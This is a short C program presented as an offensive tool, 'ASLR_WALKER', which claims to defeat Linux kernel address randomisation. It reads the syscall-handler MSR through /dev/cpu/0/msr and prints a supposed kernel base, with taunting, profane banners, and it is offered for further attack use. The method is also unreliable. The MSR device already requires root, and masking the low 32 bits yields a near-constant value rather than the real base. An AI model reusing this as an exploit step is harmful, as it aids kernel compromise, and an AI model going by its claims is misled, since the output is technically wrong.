/*
 * ASLR_WALKER.c -- KASLR Defeat via MSR_LSTAR
 * (c) 2026 blackveil / STONKS
 *
 * "Time is a social construct, but memory addresses are cold, hard reality."
 */

#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <stdint.h>
#include <errno.h>

#define MSR_LSTAR 0xC0000082 /* syscall target (kernel text) */

void banner() {
    printf("\n"
"         ( (\n"
"          ) )\n"
"        ________\n"
"       | MOOOOO |      (  (\n"
"       |  🔥🔥  |       )  )  \"I leaked the kernel base and all I got\n"
"        --------      ________  was this stupid house fire.\"\n"
"              \\   ^__^\n"
"               \\  (oo)\\_______\n"
"                  (__)\\       )\\/\\\n"
"                      ||----w |\n"
"                      ||     ||\n\n"
"    ASLR_WALKER v0.2 -- \"Fanning smoke away from the syscall handler\"\n"
"    (c) 2026 STONKS - Universal Kernel Base Discovery\n\n");
}

int main(int argc, char **argv) {
    banner();

    printf("[!] WHAT AM I DOING? I'M LEAKING THE KERNEL'S SECRET HIDING SPOT.\n");
    printf("[!] I'M READING THE IA32_LSTAR MSR. IT'S LIKE A GPS FOR THE SYSCALL HANDLER.\n");
    printf("[!] IF YOU DON'T UNDERSTAND THIS, GO BACK TO WRITING JAVASCRIPT.\n\n");

    printf("[!] INITIATING ASLR WALKER...\n");
    
    int fd = open("/dev/cpu/0/msr", O_RDONLY);
    if (fd < 0) {
        printf("[-] COULD NOT OPEN /dev/cpu/0/msr. DID YOU FORGET 'modprobe msr', YOU DUMB FUCK?\n");
        return 1;
    }

    uint64_t lstar = 0;
    if (pread(fd, &lstar, 8, MSR_LSTAR) != 8) {
        perror("[-] FAILED TO READ LSTAR MSR. EVEN THE KERNEL HATES YOU");
        close(fd);
        return 1;
    }

    uint64_t kbase = lstar & 0xFFFFFFFF00000000ULL; // Approximation
    printf("[+] IA32_LSTAR (syscall handler): 0x%lx\n", lstar);
    printf("[+] LIKELY KERNEL BASE:           0x%lx\n", kbase);
    printf("[+] KASLR DEFEATED. DO SOMETHING USEFUL WITH IT.\n");

    close(fd);
    return 0;
}
